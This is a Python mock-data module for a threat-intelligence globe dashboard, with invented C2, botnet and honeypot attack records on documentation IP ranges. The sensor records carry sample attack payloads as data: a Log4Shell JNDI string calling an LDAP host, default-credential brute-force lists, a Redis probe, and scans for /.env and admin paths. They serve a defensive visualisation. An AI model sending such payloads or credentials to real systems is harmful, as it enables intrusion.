"""
mock_data.py
------------
Sample data so the globe shows a *fully populated* picture on the first run,
before you have any API keys. Addresses, networks and companies are made up. Each record carries the same rich fields the real
collectors produce, so the click-to-inspect dossier looks real immediately.
"""

from .. import config


def threat_points():
    """Project 1 layer: malicious infrastructure, with full detail."""
    samples = [
        # ip, lat, lng, country, kind, label, asn, org, port, jarm, first_seen
        ("203.0.113.10", 55.75, 37.62, "Russia", "c2", "Cobalt Strike", "AS64496", "Example Hosting", 443, "2ad2ad0002ad2ad22c42d42d000000faddce16a3e0dd44f5a4e0d9e5f2b9f0e", "2026-05-30"),
        ("203.0.113.11", 1.35, 103.82, "Singapore", "c2", "Sliver", "AS64497", "Example Cloud", 8443, "29d29d00029d29d00042d42d000000e2a5f6b1e6e8f6a8b7c9d0e1f2a3b4c5", "2026-06-02"),
        ("203.0.113.12", 50.11, 8.68, "Germany", "botnet", "Emotet", "AS64498", "Example Network", 8080, None, "2026-06-01"),
        ("203.0.113.13", 52.37, 4.90, "Netherlands", "botnet", "QakBot", "AS64499", "Example Servers", 995, None, "2026-05-28"),
        ("203.0.113.14", 39.90, 116.40, "China", "c2", "Metasploit", "AS64500", "Example Telecom", 4444, None, "2026-06-03"),
        ("203.0.113.15", 40.71, -74.00, "United States", "malware", "URLhaus host", "AS64501", "Example Droplets", 80, None, "2026-06-04"),
        ("203.0.113.16", 48.85, 2.35, "France", "botnet", "Dridex", "AS64502", "Example Data Centre", 443, None, "2026-05-27"),
        ("203.0.113.17", 41.01, 28.97, "Turkey", "c2", "Havoc", "AS64503", "Example Telekom", 443, "1dd1dd00021dd1dd00042d42d000000b4e7f8a9b0c1d2e3f4a5b6c7d8e9f0a", "2026-06-05"),
        ("203.0.113.18", 59.91, 10.75, "Norway", "botnet", "TrickBot", "AS64504", "Example Colo", 449, None, "2026-05-26"),
        ("203.0.113.19", -34.60, -58.38, "Argentina", "malware", "URLhaus host", "AS64505", "Example Host", 80, None, "2026-06-04"),
    ]
    events = []
    for ip, lat, lng, country, kind, label, asn, org, port, jarm, first_seen in samples:
        meta = {"asn": asn, "org": org, "port": port, "first_seen": first_seen}
        if jarm:
            meta["jarm"] = jarm
        events.append({
            "layer": "threat", "kind": kind, "source": "mock", "ip": ip,
            "lat": lat, "lng": lng, "country": country, "label": label, "meta": meta,
        })
    return events


def sensor_arcs():
    """Project 3 layer: attacks on your sensor, with GreyNoise-style detail."""
    attackers = [
        # ip, lat, lng, country, label, asn, org, dport, classification, tags, payload, ja3
        ("203.0.113.20", 55.75, 37.62, "Russia", "SSH brute force", "AS64506", "Example Digital", 22, "malicious",
         ["ssh-bruteforce", "credential-stuffing"], "root:admin | root:123456 | admin:admin", "ec74a5c51106f0419184d0dd08fb05bc"),
        ("203.0.113.21", 1.35, 103.82, "Singapore", "Web exploit scan", "AS64501", "Example Droplets", 443, "malicious",
         ["cve-2021-44228", "log4shell"], "GET /?x=${jndi:ldap://203.0.113.21/a}", "51c64c77e60f3980eea90869b68c58a8"),
        ("203.0.113.22", -23.55, -46.63, "Brazil", "Telnet login attempt", "AS64507", "Example Metal", 23, "malicious",
         ["mirai", "iot-botnet"], "root:xc3511 | root:vizxv", None),
        ("203.0.113.23", 52.37, 4.90, "Netherlands", "Redis probe", "AS64508", "Example Volume", 6379, "suspicious",
         ["redis-unauth", "recon"], "INFO\\r\\nCONFIG GET dir", None),
        ("203.0.113.24", 23.13, 113.26, "China", "RDP brute force", "AS64509", "Example Net", 3389, "malicious",
         ["rdp-bruteforce"], "administrator:Password1 | admin:Welcome1", None),
        ("203.0.113.25", 50.45, 30.52, "Ukraine", "HTTP path scan", "AS64510", "Example Line", 80, "benign",
         ["scanner", "mass-scan"], "GET /.env | GET /wp-login.php | GET /admin", None),
    ]
    events = []
    for ip, lat, lng, country, label, asn, org, dport, cls, tags, payload, ja3 in attackers:
        meta = {"asn": asn, "org": org, "dport": dport, "classification": cls, "tags": tags}
        if payload:
            meta["payload"] = payload
        if ja3:
            meta["ja3"] = ja3
        events.append({
            "layer": "sensor", "kind": "attack", "source": "mock", "ip": ip,
            "lat": lat, "lng": lng, "country": country, "label": label, "meta": meta,
            "dst_lat": config.SENSOR_LAT, "dst_lng": config.SENSOR_LNG,
        })
    return events


def all_mock():
    return threat_points() + sensor_arcs()
